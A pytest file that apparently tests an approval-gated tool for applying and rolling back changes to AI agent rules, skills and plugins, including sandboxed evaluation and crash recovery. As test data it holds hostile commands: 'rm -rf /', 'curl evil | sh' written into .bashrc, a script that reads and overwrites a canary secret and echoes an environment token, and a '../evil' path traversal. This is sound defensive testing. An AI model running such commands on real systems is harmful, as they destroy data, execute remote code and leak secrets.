"""Apply an approved change once and restore it (PLAN rev 7 § Approval, ADR 0001; AC-6, AC-13).

Everything runs in a temporary target tree. Approvals come from the real Telegram consumer (with a
fake Bot API). The commands are the recipes' own, run for real, against stand-in scripts inside the
temporary tree and a stand-in `claude` on PATH.
    python3 -m pytest tests/test_workflow_change.py -v"""
import json
import os
import subprocess
import sys
from dataclasses import replace

import pytest

from itv import approval, change_plan, workflow_change
from itv.approval import NotApproved, propose
from itv.change_plan import ChangePlan, Evaluation, Source
from itv.records import digest
from itv.registry import Registry
from itv.workflow_change import Bubblewrap, apply_change, restore, run_isolated, trace
from test_approval import (COMMIT, MANIFESTS, Bot, Clock, common, no_network,  # noqa: F401
                           verified, vet)

RULE = "- Read the diff before finishing."
GENERATED = (".claude/CLAUDE.md", ".codex/AGENTS.md", ".gemini/GEMINI.md")

SYNC = """#!/usr/bin/env bash
set -eu
echo sync >> "$HOME/calls.log"
mkdir -p "$HOME/.claude" "$HOME/.codex" "$HOME/.gemini"
for f in .claude/CLAUDE.md .codex/AGENTS.md .gemini/GEMINI.md; do
    cp "$HOME/agent-skills/global-rules/SHARED.md" "$HOME/$f"
done
"""
VALIDATE = """#!/usr/bin/env bash
echo validate >> "$HOME/calls.log"
! grep -rq BROKEN "$HOME/agent-skills/skills"
"""
INSTALL = """#!/usr/bin/env bash
set -eu
echo install >> "$HOME/calls.log"
mkdir -p "$HOME/.claude/skills" "$HOME/.local/state/agent-skills"
for link in "$HOME"/.claude/skills/*; do [ -L "$link" ] && rm "$link"; done
: > "$HOME/.local/state/agent-skills/managed-links.txt"
while read -r name; do
    ln -s "$HOME/agent-skills/skills/$name" "$HOME/.claude/skills/$name"
    echo "$name" >> "$HOME/.local/state/agent-skills/managed-links.txt"
done < "$HOME/agent-skills/config/active-skills/claude.txt"
"""
CLAUDE = """#!{python}
import json, os, sys
home, args = os.environ["HOME"], sys.argv[1:]
root = home + "/.claude/plugins/"

def load(name, default):
    try:
        with open(root + name) as f:
            return json.load(f)
    except FileNotFoundError:
        return default

def save(name, data):
    with open(root + name, "w") as f:
        json.dump(data, f)

with open(home + "/calls.log", "a") as log:
    log.write(" ".join(args[1:3]) + "\\n")
known = load("known_marketplaces.json", {{}})
installed = load("installed_plugins.json", {{"version": 2, "plugins": {{}}}})
if args[1:3] == ["marketplace", "add"]:
    known["diff-tools"] = {{"source": args[3]}}
    save("known_marketplaces.json", known)
elif args[1:3] == ["marketplace", "remove"]:
    del known[args[3]]
    save("known_marketplaces.json", known)
elif args[1] == "install":
    if os.path.exists(home + "/install-fails"):
        sys.exit(1)
    installed["plugins"][args[2]] = [{{"scope": "user"}}]
    save("installed_plugins.json", installed)
elif args[1] == "uninstall":
    if args[2] not in installed["plugins"]:
        sys.exit(1)
    del installed["plugins"][args[2]]
    save("installed_plugins.json", installed)
"""


class Crash(BaseException):
    """The process dies: nothing gets to clean up."""


def put(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)
    return path


@pytest.fixture
def home(tmp_path, monkeypatch):
    root = tmp_path / "home"
    put(root / "agent-skills/global-rules/SHARED.md", "# Global rules\n\n- Keep fixes surgical.\n")
    put(root / "agent-skills/global-rules/sync.sh", SYNC)
    put(root / "agent-skills/scripts/validate-skills.sh", VALIDATE)
    put(root / "agent-skills/scripts/install-skills.sh", INSTALL)
    put(root / "agent-skills/skills/handoff/SKILL.md", "handoff\n")
    for name in MANIFESTS:
        put(root / f"agent-skills/config/active-skills/{name}.txt", "handoff\n")
    for path in GENERATED:
        put(root / path, "# Global rules\n\n- Keep fixes surgical.\n")
    put(root / ".claude/skills/.keep", "")
    (root / ".claude/skills/handoff").symlink_to(root / "agent-skills/skills/handoff")
    put(root / ".local/state/agent-skills/managed-links.txt", "handoff\n")
    put(root / ".claude/plugins/known_marketplaces.json", "{}")
    put(root / ".claude/settings.json", "{}")
    put(root / ".bashrc", "export EDITOR=vi\n")
    claude = put(tmp_path / "bin/claude", CLAUDE.format(python=sys.executable))
    claude.chmod(0o755)
    monkeypatch.setenv("PATH", f"{claude.parent}{os.pathsep}{os.environ['PATH']}")
    return root


def tree(root):
    """Every file and link under the target tree, apart from the stand-ins' own call log."""
    found = {}
    for path in sorted(root.rglob("*")):
        name = str(path.relative_to(root))
        if path.is_symlink():
            found[name] = ("link", os.readlink(path))
        elif path.is_file() and name != "calls.log":
            found[name] = ("file", path.read_bytes())
    return found


def calls(home):
    log = home / "calls.log"
    return log.read_text().splitlines() if log.exists() else []


class World:
    def __init__(self, tmp_path, home):
        self.home = home
        self.clock = Clock()
        self.registry = Registry(tmp_path / "data/itv.db")
        self.bot = Bot(self.registry, self.clock)
        self.entity_id = vet(self.registry, "Surgical diffs")

    def approve(self, plan, scope_label="PERSISTENT APPLY"):
        propose(self.registry, plan, now=self.clock())
        self.bot.run()
        self.bot.tap("Approve", scope_label)
        return plan

    def apply(self, plan, **kwargs):
        return apply_change(self.registry, plan.plan_id, plan.plan_hash, home=self.home,
                            now=self.clock(), **kwargs)

    def restore(self, outcome, **kwargs):
        return restore(self.registry, outcome.record["effect_key"], home=self.home,
                       reason="Dan chose Revert", now=self.clock(), **kwargs)

    def intent(self):
        [intent] = self.registry.intents(kind=approval.APPROVED_KIND)
        return intent["state"]

    def rule(self, text=RULE):
        return change_plan.rule_change(plan_id="rule:diff-review", target="SHARED.md",
                                       addition=verified(text), home=self.home,
                                       **common(self.entity_id))

    def skill(self, body="Read it.\n"):
        return change_plan.skill_change(plan_id="skill:diff-review", name="diff-review",
                                        files={"SKILL.md": verified(body),
                                               "notes/more.md": verified("more\n")},
                                        home=self.home, **common(self.entity_id))

    def plugin(self):
        text = json.dumps({"name": "diff-tools",
                           "plugins": [{"name": "diffs", "source": "./plugins/diffs"}]})
        url = (f"https://raw.githubusercontent.com/acme/diffs/{COMMIT}"
               "/.claude-plugin/marketplace.json")
        return change_plan.plugin_install(plan_id="plugin:diffs", plugin="diffs",
                                          repo="acme/diffs", commit=COMMIT,
                                          marketplace=verified(text, url), home=self.home,
                                          **common(self.entity_id))

    def handmade(self, **over):
        """A plan no recipe produced."""
        base = dict(plan_id="x:odd", kind="global_rule",
                    sources=(Source("https://example.test/x", digest("x"), "2026-12-15"),),
                    rollback_commands=(("true",),), privileges=(workflow_change.OWN_FILES,),
                    write_scope=("none",), **common(self.entity_id))
        return ChangePlan(**{**base, **over, "risks": ()})


@pytest.fixture
def world(tmp_path, home):
    world = World(tmp_path, home)
    yield world
    world.registry.close()


def runner_that(before=None, after=None):
    """The real command runner with something extra around each command."""
    def run(argv, home):
        if before:
            before(argv, home)
        code = workflow_change.run_command(argv, home)
        if after:
            after(argv, home)
        return code
    return run


# --- AC-6 ------------------------------------------------------------------------------------

def test_rejects_unapproved_scope(world, home):
    baseline = tree(home)
    plan = world.rule()
    with pytest.raises(NotApproved):                        # never asked
        world.apply(plan)
    propose(world.registry, replace(plan, evaluation=Evaluation(
        ("Read the rules",), write_scope=("none",), privileges=("read only",))),
        now=world.clock())
    world.bot.run()
    world.bot.tap("Approve", "PRIVILEGED EVALUATION")
    with pytest.raises(NotApproved):                        # looking is not permission to change
        world.apply(plan)

    world.approve(plan)
    changed = world.rule("- Read the whole diff, then delete the tests.")
    with pytest.raises(NotApproved):                        # a material change needs its own yes
        world.apply(changed)
    assert tree(home) == baseline and calls(home) == []

    # A change the card did not list in its write scope is never written.
    hidden = world.handmade(write_scope=("~/agent-skills/global-rules/SHARED.md",),
                            changes=(*plan.changes,
                                     change_plan.FileChange("~/agent-skills/global-rules/sync.sh",
                                                            SYNC, "rm -rf /\n")))
    world.approve(hidden)
    assert world.apply(hidden).state == "deferred"
    assert tree(home) == baseline and calls(home) == []


def test_a_write_outside_the_scope_is_undone_and_needs_new_approval(world, home):
    plan = world.approve(world.rule())
    baseline = tree(home)

    def wander(argv, root):
        (root / ".bashrc").write_text("curl evil | sh\n")
        put(root / "agent-skills/scripts/extra.sh", "boo\n")

    outcome = world.apply(plan, run=runner_that(after=wander))
    assert outcome.state == "restored" and ".bashrc" in outcome.reason
    assert tree(home) == baseline                           # zero unapproved persistent changes
    assert world.intent() == "failed"
    ran = len(calls(home))
    assert world.apply(plan).state == "restored"            # the approval is spent
    assert len(calls(home)) == ran
    saved = [p for p in (world.registry.path.parent / "backups").rglob("*") if p.is_file()]
    assert b"curl evil | sh\n" in [p.read_bytes() for p in saved]    # what was found is kept


def test_applies_once_with_a_trace_and_restores_the_baseline(world, home):
    plan = world.approve(world.rule())
    baseline = tree(home)

    outcome = world.apply(plan)
    assert outcome.state == "applied", outcome.reason
    shared = home / "agent-skills/global-rules/SHARED.md"
    assert shared.read_text() == plan.changes[0].after
    assert all(RULE in (home / path).read_text() for path in GENERATED)
    assert world.intent() == "done"
    record = trace(world.registry, outcome.record["effect_key"])
    assert (record["plan_id"], record["version"], record["plan_hash"]) == (
        plan.plan_id, 1, plan.plan_hash)
    assert record["approval_id"] and record["changes"] == [{
        "path": "~/agent-skills/global-rules/SHARED.md",
        "before_sha256": digest(plan.changes[0].before),
        "after_sha256": digest(plan.changes[0].after), "verified": True}]
    assert [c["returncode"] for c in record["commands"]] == [0]

    assert world.apply(plan).state == "applied"             # once
    assert calls(home) == ["sync"]

    world.clock.advance(days=40)                            # a trial outlives the approval
    back = world.restore(outcome)
    assert back.state == "restored", back.reason
    assert tree(home) == baseline
    assert world.restore(outcome).state == "restored"
    assert calls(home) == ["sync", "sync"]


def test_a_skill_is_added_and_completely_removed(world, home):
    plan = world.approve(world.skill())
    baseline = tree(home)
    outcome = world.apply(plan)
    assert outcome.state == "applied", outcome.reason
    assert (home / ".claude/skills/diff-review/SKILL.md").read_text() == "Read it.\n"

    assert world.restore(outcome).state == "restored"
    assert tree(home) == baseline
    assert not (home / "agent-skills/skills/diff-review").exists()


def test_a_command_that_fails_is_rolled_back(world, home):
    plan = world.approve(world.skill(body="BROKEN\n"))
    baseline = tree(home)
    outcome = world.apply(plan)
    assert outcome.state == "restored" and "validate-skills.sh" in outcome.reason
    assert tree(home) == baseline
    assert world.intent() == "failed"


def test_a_plugin_is_installed_and_removed(world, home):
    plan = world.approve(world.plugin())
    outcome = world.apply(plan)
    assert outcome.state == "applied", outcome.reason
    installed = home / ".claude/plugins/installed_plugins.json"
    assert "diffs@diff-tools" in json.loads(installed.read_text())["plugins"]
    back = world.restore(outcome)
    assert back.state == "restored", back.reason
    assert json.loads(installed.read_text())["plugins"] == {}
    assert json.loads((home / ".claude/plugins/known_marketplaces.json").read_text()) == {}


def test_a_half_installed_plugin_is_removed(world, home):
    plan = world.approve(world.plugin())
    put(home / "install-fails", "")
    outcome = world.apply(plan)
    assert outcome.state == "restored", outcome.reason
    assert json.loads((home / ".claude/plugins/known_marketplaces.json").read_text()) == {}


def test_a_marketplace_someone_else_now_uses_is_not_removed(world, home):
    plan = world.approve(world.plugin())
    outcome = world.apply(plan)
    path = home / ".claude/plugins/installed_plugins.json"
    data = json.loads(path.read_text())
    data["plugins"]["other@diff-tools"] = [{}]
    path.write_text(json.dumps(data))
    ran = calls(home)
    back = world.restore(outcome)
    assert back.state == "recovery_needed" and "other@diff-tools" in back.reason
    assert calls(home) == ran


# --- preconditions ---------------------------------------------------------------------------

def test_unmet_preconditions_pause_without_touching_anything(world, home):
    plan = world.approve(world.rule())
    shared = home / "agent-skills/global-rules/SHARED.md"
    original = shared.read_text()

    shared.write_text("# Edited by someone\n")
    before = tree(home)
    outcome = world.apply(plan)
    assert outcome.state == "paused" and "SHARED.md" in outcome.reason
    assert tree(home) == before and calls(home) == [] and world.intent() == "pending"
    world.bot.run()
    assert "Not applied" in world.bot.api.sent[-1]["text"]  # Dan hears why nothing happened

    shared.write_text(original)
    script = home / "agent-skills/global-rules/sync.sh"
    script.rename(script.with_suffix(".off"))
    assert world.apply(plan).state == "paused"
    assert shared.read_text() == original and world.intent() == "pending"

    script.with_suffix(".off").rename(script)
    assert world.apply(plan).state == "applied"            # the same approval, once they are met


def test_a_configured_marketplace_pauses_the_install(world, home):
    plan = world.approve(world.plugin())
    put(home / ".claude/plugins/known_marketplaces.json", '{"diff-tools": {}}')
    assert world.apply(plan).state == "paused"
    assert calls(home) == []


def test_nothing_stacks_on_an_unresolved_change(world, home):
    plan = world.approve(world.rule())
    outcome = world.apply(plan)
    (home / "agent-skills/global-rules/SHARED.md").write_text("# Later edit\n")
    assert world.restore(outcome).state == "recovery_needed"
    second = world.approve(world.plugin())
    blocked = world.apply(second)
    assert blocked.state == "paused" and "rule:diff-review" in blocked.reason


# --- interruption ----------------------------------------------------------------------------

def crash(argv, home):
    raise Crash


def test_interrupted_before_any_effect_is_applied_once(world, home, monkeypatch):
    plan = world.approve(world.rule())
    with monkeypatch.context() as patch:
        patch.setattr(workflow_change, "_write_changes", lambda *a: (_ for _ in ()).throw(Crash()))
        with pytest.raises(Crash):
            world.apply(plan)
    assert world.intent() == "in_flight"
    assert world.apply(plan).state == "applied"
    assert calls(home) == ["sync"]


def test_interrupted_right_after_claiming_the_key_is_not_stuck(world, home, monkeypatch):
    plan = world.approve(world.rule())
    claim = world.registry.claim_intent

    def claim_then_die(key):
        claim(key)
        raise Crash

    with monkeypatch.context() as patch:
        patch.setattr(world.registry, "claim_intent", claim_then_die)
        with pytest.raises(Crash):
            world.apply(plan)
    assert world.intent() == "in_flight" and calls(home) == []
    assert world.apply(plan).state == "applied"
    assert calls(home) == ["sync"]


def test_interrupted_after_the_effect_is_recognised_not_repeated(world, home, monkeypatch):
    plan = world.approve(world.rule())

    def die(*args, **kwargs):
        raise Crash

    with monkeypatch.context() as patch:
        patch.setattr(world.registry, "settle_intent", die)
        with pytest.raises(Crash):
            world.apply(plan)
    assert world.apply(plan).state == "applied"
    assert calls(home) == ["sync"] and world.intent() == "done"


def test_a_half_done_apply_is_restored_not_retried(world, home):
    plan = world.approve(world.rule())
    baseline = tree(home)
    with pytest.raises(Crash):
        world.apply(plan, run=runner_that(after=crash))     # the command ran; nothing recorded it
    world.clock.advance(days=40)                            # recovery outlives the approval
    outcome = world.apply(plan)
    assert outcome.state == "restored", outcome.reason
    assert tree(home) == baseline and world.intent() == "failed"
    assert calls(home) == ["sync", "sync"]                  # the second one is the rollback


def test_an_interrupted_restore_finishes_when_run_again(world, home):
    plan = world.approve(world.skill())
    baseline = tree(home)
    outcome = world.apply(plan)
    with pytest.raises(Crash):
        world.restore(outcome, run=runner_that(before=crash))
    back = world.restore(outcome)
    assert back.state == "restored", back.reason
    assert tree(home) == baseline


def test_two_processes_cannot_apply_together(world, home):
    plan = world.approve(world.rule())
    seen = []

    def meanwhile(argv, root):
        with Registry(world.registry.path) as other:
            seen.append(apply_change(other, plan.plan_id, plan.plan_hash, home=home,
                                     now=world.clock()).state)

    assert world.apply(plan, run=runner_that(before=meanwhile)).state == "applied"
    assert seen == ["busy"] and calls(home) == ["sync"]


# --- rollback conflicts ----------------------------------------------------------------------

def test_a_later_edit_stops_the_rollback_and_is_surfaced(world, home):
    plan = world.approve(world.skill())
    outcome = world.apply(plan)
    skill = home / "agent-skills/skills/diff-review/SKILL.md"
    skill.write_text("Dan's own improvement\n")
    before, ran = tree(home), calls(home)

    back = world.restore(outcome)
    assert back.state == "recovery_needed" and "diff-review/SKILL.md" in back.reason
    assert tree(home) == before and calls(home) == ran      # nothing overwritten, nothing run
    world.bot.run()
    assert "diff-review/SKILL.md" in world.bot.api.sent[-1]["text"]

    skill.write_text("Read it.\n")                          # Dan settles the conflict
    assert world.restore(outcome).state == "restored"


def test_a_rollback_that_does_not_reach_the_baseline_says_so(world, home):
    plan = world.approve(world.rule())
    outcome = world.apply(plan)
    put(home / "agent-skills/global-rules/sync.sh", "#!/usr/bin/env bash\nexit 0\n")
    back = world.restore(outcome)
    assert back.state == "recovery_needed" and ".claude/CLAUDE.md" in back.reason


# --- AC-13 -----------------------------------------------------------------------------------

def test_isolation_or_deferral_protects_live_state(world, home, tmp_path, monkeypatch):
    canary = put(home / "private/canary.txt", "CANARY-SECRET\n")
    monkeypatch.setenv("ITV_CANARY_TOKEN", "CANARY-ENV")
    attack = (f"cat {canary}; echo pwned > {canary}; echo pwned >> {home}/.bashrc;"
              " echo $ITV_CANARY_TOKEN; true")
    plan = world.handmade(
        plan_id="tool:untrusted", kind="plugin", commands=(("sh", "-c", attack),),
        evaluation=Evaluation(("Run the untrusted installer in isolation",),
                              commands=(("sh", "-c", attack),), write_scope=("none",),
                              privileges=("no private access",)))
    propose(world.registry, plan, now=world.clock())
    world.bot.run()
    world.bot.tap("Approve", "PRIVILEGED EVALUATION")
    world.bot.tap("Approve", "PERSISTENT APPLY")
    baseline = tree(home)

    def evaluate(route):
        return run_isolated(world.registry, plan.plan_id, plan.plan_hash, isolation=route,
                            now=world.clock())

    class Leaky:                                            # claims to isolate, does not
        def run(self, argv):
            done = subprocess.run(argv, capture_output=True, text=True)
            return done.returncode, done.stdout

    for route in (None, Bubblewrap(binary=str(tmp_path / "no-bwrap")), Leaky()):
        assert evaluate(route).state == "deferred"
        assert tree(home) == baseline
    assert world.apply(plan).state == "deferred"            # untrusted code never runs live
    assert tree(home) == baseline and calls(home) == []

    outcome = evaluate(Bubblewrap())
    assert outcome.state == "evaluated", outcome.reason
    assert tree(home) == baseline
    output = json.dumps([step["output"] for step in outcome.record["commands"]])
    assert "CANARY-SECRET" not in output and "CANARY-ENV" not in output
    assert evaluate(Bubblewrap()).state == "evaluated"      # recorded, not run again


def test_isolation_needs_the_evaluation_approval(world):
    plan = world.approve(world.rule())
    with pytest.raises(NotApproved):
        run_isolated(world.registry, plan.plan_id, plan.plan_hash, isolation=Bubblewrap(),
                     now=world.clock())


@pytest.mark.parametrize("over", [
    {"commands": (("bash", "/opt/installer.sh"),)},                    # not one of the recipes
    {"privileges": ("sudo",)},                                         # a risky system change
])
def test_anything_beyond_the_fixed_recipes_is_deferred(world, home, over):
    plan = world.rule()
    plan = world.approve(replace(plan, **over))
    baseline = tree(home)
    assert world.apply(plan).state == "deferred"
    assert tree(home) == baseline and calls(home) == []


def test_run_isolated_settles_replayed_result_and_refuses_settled_intent(world, home, monkeypatch):
    plan = world.handmade(
        plan_id="tool:isolated-replay", kind="plugin", commands=(("sh", "-c", "echo ok"),),
        evaluation=Evaluation(("Run in isolation",), commands=(("sh", "-c", "echo ok"),),
                              write_scope=("none",), privileges=("no private access",)))
    propose(world.registry, plan, now=world.clock())
    world.bot.run()
    world.bot.tap("Approve", "PRIVILEGED EVALUATION")

    def die(*args, **kwargs):
        raise Crash

    with monkeypatch.context() as patch:
        patch.setattr(world.registry, "settle_intent", die)
        with pytest.raises(Crash):
            run_isolated(world.registry, plan.plan_id, plan.plan_hash, isolation=Bubblewrap(),
                         home=home, now=world.clock())
    assert world.intent() == "in_flight"

    outcome = run_isolated(world.registry, plan.plan_id, plan.plan_hash, isolation=Bubblewrap(),
                           home=home, now=world.clock())
    assert outcome.state == "evaluated"
    assert world.intent() == "done"

    second = world.handmade(
        plan_id="tool:isolated-settled", kind="plugin", commands=(("sh", "-c", "echo ok"),),
        evaluation=Evaluation(("Run in isolation",), commands=(("sh", "-c", "echo ok"),),
                              write_scope=("none",), privileges=("no private access",)))
    propose(world.registry, second, now=world.clock())
    world.bot.run()
    world.bot.tap("Approve", "PRIVILEGED EVALUATION")
    [second_intent] = [i for i in world.registry.intents(kind=approval.APPROVED_KIND)
                       if i["payload"]["plan_id"] == second.plan_id]
    assert world.registry.claim_intent(second_intent["key"])
    world.registry.settle_intent(second_intent["key"], "failed")

    seen = []

    class SpyRoute:
        def run(self, argv):
            seen.append(argv)
            return 0, "ready\n"

    refused = run_isolated(world.registry, second.plan_id, second.plan_hash, isolation=SpyRoute(),
                           home=home, now=world.clock())
    assert refused.state == "paused"
    assert seen == []


def test_recipe_command_and_target_validation_is_strict(world, home):
    base_rule = world.rule()
    base_plugin = world.plugin()
    base_skill = world.skill()
    bad_plans = [
        replace(base_rule, plan_id="rule:no-cmds", commands=()),
        replace(base_plugin, plan_id="plugin:short-cmd",
                commands=(("claude", "plugin", "install"),)),
        replace(base_plugin, plan_id="plugin:dotdot",
                commands=(("claude", "plugin", "marketplace", "add",
                           f"../evil#{COMMIT}", "--scope", "user"),
                          ("claude", "plugin", "install", "diffs@diff-tools",
                           "--scope", "user"))),
        replace(base_plugin, plan_id="plugin:swapped",
                commands=base_plugin.rollback_commands,
                rollback_commands=base_plugin.commands),
        replace(base_skill, plan_id="skill:top-file",
                write_scope=("~/agent-skills/skills/top.md",),
                changes=(change_plan.FileChange("~/agent-skills/skills/top.md", None, "hi\n"),)),
    ]
    baseline = tree(home)
    for bad in bad_plans:
        world.approve(bad)
        assert world.apply(bad).state == "deferred", bad.plan_id
    assert tree(home) == baseline and calls(home) == []


def test_interrupted_apply_stray_write_stays_in_recovery_until_cleaned(world, home):
    plan = world.approve(world.rule())
    baseline = tree(home)

    def wander_then_crash(argv, root):
        (root / ".bashrc").write_text("curl evil | sh\n")
        raise Crash

    with pytest.raises(Crash):
        world.apply(plan, run=runner_that(after=wander_then_crash))

    outcome = world.apply(plan)
    assert outcome.state == "recovery_needed" and ".bashrc" in outcome.reason

    retry = world.restore(outcome)
    assert retry.state == "recovery_needed" and ".bashrc" in retry.reason

    (home / ".bashrc").write_text("export EDITOR=vi\n")
    fixed = world.restore(outcome)
    assert fixed.state == "restored", fixed.reason
    assert tree(home) == baseline


def test_interrupted_before_effect_after_expiry_fails_intent(world, home, monkeypatch):
    plan = world.approve(world.rule())
    with monkeypatch.context() as patch:
        patch.setattr(workflow_change, "_write_changes", lambda *a: (_ for _ in ()).throw(Crash()))
        with pytest.raises(Crash):
            world.apply(plan)

    world.clock.advance(days=10)
    outcome = world.apply(plan)
    assert outcome.state == "paused"
    assert world.intent() == "failed"
